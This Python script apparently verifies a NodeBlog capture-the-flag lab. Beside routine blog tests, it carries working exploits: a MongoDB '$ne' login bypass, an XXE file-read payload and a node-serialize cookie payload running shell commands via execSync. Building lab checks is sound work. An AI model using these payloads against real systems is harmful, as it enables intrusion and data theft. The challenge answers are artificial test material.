#!/usr/bin/env python3
"""Manual development verifier: HTTP-only, no Docker socket or target exec."""
import html
import http.cookiejar
import json
import os
import re
import socket
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("TARGET_URL", "http://nodeblog-target:5000").rstrip("/")
parsed_base = urllib.parse.urlsplit(BASE)
if parsed_base.port != 5000 or not parsed_base.hostname:
    raise SystemExit("NodeBlog player must start at the target's literal IP:5000 entry")
socket.inet_aton(parsed_base.hostname)
print(f"PASS: initial NodeBlog requests use literal IP:5000 ({parsed_base.hostname})")
CHALLENGE_MODE = os.environ.get("CHALLENGE_MODE", "complete")
if CHALLENGE_MODE not in {"nosql", "xxe", "complete"}:
    raise SystemExit("CHALLENGE_MODE must be nosql, xxe or complete")
EXPECTED_01 = os.environ["EXPECTED_FLAG_01"]
EXPECTED_02 = os.environ["EXPECTED_FLAG_02"]
EXPECTED_03 = os.environ["EXPECTED_FLAG_03"]
for value in (EXPECTED_01, EXPECTED_02, EXPECTED_03):
    assert value.startswith("TTP{") and value.endswith("}") and len(value) == 21 and all(c in "abcdefghijklmnopqrstuvwxyz234567" for c in value[4:-1]), "invalid expected Flag format"
assert len({EXPECTED_01, EXPECTED_02, EXPECTED_03}) == 3, "Flags must be unique"

jar = http.cookiejar.CookieJar()
player = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
untrusted = urllib.request.build_opener()


def send(path, data=None, headers=None, opener=player):
    req = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    with opener.open(req, timeout=20) as resp:
        return resp.status, resp.read().decode("utf-8", "replace")


def post_json(path, value):
    return send(path, json.dumps(value).encode(), {"Content-Type": "application/json"})


def post_form(path, value, opener=player):
    return send(path, urllib.parse.urlencode(value).encode(),
                {"Content-Type": "application/x-www-form-urlencoded"}, opener=opener)


def post_form_location(path, value, opener=player):
    req = urllib.request.Request(
        BASE + path,
        data=urllib.parse.urlencode(value).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    with opener.open(req, timeout=20) as response:
        return response.status, response.read().decode("utf-8", "replace"), response.geturl()


def expect_http_error(path, expected_code, opener=player):
    try:
        send(path, opener=opener)
    except urllib.error.HTTPError as error:
        assert error.code == expected_code, (path, error.code)
        return
    raise AssertionError(f"{path} unexpectedly returned a successful response")


def upload_xml(xml):
    boundary = "nodeblog-real-xxe"
    data = (
        "--" + boundary + "\r\n"
        'Content-Disposition: form-data; name="file"; filename="post.xml"\r\n'
        "Content-Type: application/xml\r\n\r\n" +
        xml + "\r\n--" + boundary + "--\r\n"
    ).encode()
    return send("/articles/xml", data,
                {"Content-Type": "multipart/form-data; boundary=" + boundary})


def xxe_file(path):
    xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE post [<!ENTITY xxe SYSTEM "file://' + path + '">]>'
        '<post><title>Note</title><description>&xxe;</description>'
        '<markdown>Draft</markdown></post>'
    )
    status, text = upload_xml(xml)
    assert status == 200 and "Invalid XML Example" not in text, "Native XXE failed"
    return html.unescape(text)


def execute_cookie(command):
    js = "_$$ND_FUNC$$_function(){require('child_process').execSync(" + json.dumps(command) + ");}()"
    obj = json.dumps({"rce": js}, separators=(",", ":"))
    header = {"Cookie": "auth=" + urllib.parse.quote(obj, safe="")}
    status, body = send("/", headers=header, opener=untrusted)
    assert status == 200 and "Blog Articles" in body


print("[1/13] Public blog is available")
_, home = send("/")
assert "Blog Articles" in home and "UHC Qualifiers" in home
assert "Staff Notes" not in home
try:
    send("/articles/staff-notes")
    raise AssertionError("Protected staff article was public")
except urllib.error.HTTPError as err:
    assert err.code == 404

print("[2/13] Ordinary bad login behavior")
_, body = post_form("/login", {"user": "unknown", "password": "wrong"})
assert "Invalid Username" in body
_, body = post_form("/login", {"user": "admin", "password": "wrong"})
assert "Invalid Password" in body

print("[3/13] A valid username/password login opens the author interface")
normal_jar = http.cookiejar.CookieJar()
normal = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(normal_jar))
_, normal_home = post_form(
    "/login",
    {"user": "admin", "password": "IppsecSaysPleaseSubscribe"},
    opener=normal,
)
assert "New Article" in normal_home and "Upload" in normal_home
assert any(cookie.name == "auth" for cookie in normal_jar)
print("PASS: normal credentials create a working authenticated author session")

print("[4/13] Author content management: create, edit and delete")
guest = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
)
_, guest_new = send("/articles/new", opener=guest)
assert "Login" in guest_new and "New Article" not in guest_new
_, guest_delete = post_form("/articles/test/delete", {}, opener=guest)
assert "Login" in guest_delete and "New Article" not in guest_delete

_, created, created_url = post_form_location("/articles", {
    "title": "Business Acceptance Draft",
    "description": "Created through the normal author interface",
    "markdown": "A saved draft for the NodeBlog business workflow.",
}, opener=normal)
created_slug = created_url.rstrip("/").rsplit("/", 1)[-1]
assert created_slug.startswith("business-acceptance-draft-")
assert "Business Acceptance Draft" in created
_, author_home = send("/", opener=normal)
assert f'href="/articles/{created_slug}"' in author_home
assert f'action="/articles/{created_slug}/delete"' in author_home

_, edit_form = send(f"/articles/{created_slug}/edit", opener=normal)
assert "Edit Article" in edit_form and "Created through the normal author interface" in edit_form
_, edited, edited_url = post_form_location(f"/articles/{created_slug}/edit", {
    "title": "Business Acceptance Draft Updated",
    "description": "Updated through the existing article editor",
    "markdown": "The same article was updated in place.",
}, opener=normal)
assert edited_url.endswith("/articles/" + created_slug)
assert "Business Acceptance Draft Updated" in edited
_, author_home = send("/", opener=normal)
assert author_home.count(f'href="/articles/{created_slug}"') == 1
assert "Business Acceptance Draft Updated" in author_home

_, deleted_home, delete_url = post_form_location(
    f"/articles/{created_slug}/delete", {}, opener=normal
)
assert delete_url.rstrip("/").endswith(":5000")
assert "Business Acceptance Draft Updated" not in deleted_home
expect_http_error(f"/articles/{created_slug}", 404, opener=normal)
print("PASS: create persists, edit updates the same record, delete removes it; guest cannot manage articles")

_, normal_logout = post_form("/logout", {}, opener=normal)
assert "Login" in normal_logout and "New Article" not in normal_logout
_, normal_protected = send("/articles/new", opener=normal)
assert "Login" in normal_protected and "New Article" not in normal_protected
print("PASS: ordinary login session logout revokes author access")

print("[5/13] URL-encoded bracket input remains scalar")
_, body = post_form("/login", {"user": "admin", "password[$ne]": "wrong" })
assert "Invalid Password" in body or "Invalid Username" in body

print("[6/13] Real MongoDB operator authentication bypass")
_, home = post_json("/login", {"user": "admin", "password": {"$ne": "wrong"}})
assert "New Article" in home and "Upload" in home
assert any(c.name == "auth" for c in jar)

print("[7/13] Challenge 01 Flag is in protected article data")
_, staff = send("/articles/staff-notes")
assert EXPECTED_01 in staff
print("PASS: Flag 01 reached after the intended NoSQL authentication bypass", flush=True)
if CHALLENGE_MODE == "nosql":
    print("ACCEPTANCE PASS: Backstage Pass completed from a clean target", flush=True)
    raise SystemExit(0)

print("PASS: checking normal article edit flow")
_, edit_form = send("/articles/my-first-node-app/edit")
assert "Edit Article" in edit_form and 'action="/articles/my-first-node-app/edit"' in edit_form
_, edited = post_form("/articles/my-first-node-app/edit", {
    "title": "My First Node App — Updated",
    "description": "Edited through the normal article editor",
    "markdown": "A saved blog update"
})
assert "My First Node App — Updated" in edited
assert "Edited through the normal article editor" in edited
_, edited_home = send("/")
assert edited_home.count('href="/articles/my-first-node-app"') == 1
assert "My First Node App — Updated" in edited_home
print("PASS: edit updates the original MongoDB article without creating a duplicate")

print("[8/13] Legitimate XML import fills the editor and can be saved")
_, editor = upload_xml(
    "<post><title>Imported XML Draft</title><description>Alpha from XML</description>"
    "<markdown>Beta from XML</markdown></post>"
)
assert "New Article" in editor and "Imported XML Draft" in editor
assert "Alpha from XML" in editor and "Beta from XML" in editor
_, imported, imported_url = post_form_location("/articles", {
    "title": "Imported XML Draft",
    "description": "Alpha from XML",
    "markdown": "Beta from XML",
})
imported_slug = imported_url.rstrip("/").rsplit("/", 1)[-1]
assert imported_slug.startswith("imported-xml-draft-")
assert "Imported XML Draft" in imported
_, public_home = send("/")
assert f'href="/articles/{imported_slug}"' in public_home
print("PASS: a normal XML import can be reviewed in the editor and persisted as an article")

print("[9/13] Real libxml2 XXE discloses application source")
source = xxe_file("/opt/blog/server.js")
assert "require('node-serialize')" in source
assert "serialize.unserialize" in source and "cookie_secret" in source

print("[10/13] Challenge 02 Flag is retrieved through XXE")
xxe_result = xxe_file("/opt/blog/challenge-data/xxe-flag.txt")
assert EXPECTED_02 in xxe_result
print("PASS: Flag 02 reached through the real XML external entity parser", flush=True)
if CHALLENGE_MODE == "xxe":
    print("ACCEPTANCE PASS: Paper Trail completed from a clean target", flush=True)
    raise SystemExit(0)

print("[11/13] Real node-serialize IIFE executes an OS command")
execute_cookie("id > /tmp/nodeblog-rce-proof")
assert "uid=10001(nodeblog)" in xxe_file("/tmp/nodeblog-rce-proof")

print("[12/13] Challenge 03 Flag is retrieved through the real RCE path")
execute_cookie("cat /home/nodeblog/user.txt > /tmp/nodeblog-flag03-proof")
assert EXPECTED_03 in xxe_file("/tmp/nodeblog-flag03-proof")
print("PASS: Flag 03 reached through node-serialize command execution")

print("[13/13] Final Flag is not a public static route")
try:
    send("/user.txt")
    raise AssertionError("Flag leaked over static HTTP")
except urllib.error.HTTPError as err:
    assert err.code == 404

_, logged_out = post_form("/logout", {})
assert "Login" in logged_out and "New Article" not in logged_out
_, after_logout = send("/articles/new")
assert "Login" in after_logout and "New Article" not in after_logout
print("PASS: logout clears the real authentication cookie and protects editing")

print("ACCEPTANCE PASS: Ghost Session completed from a clean target; all three Flags reached through their intended paths")
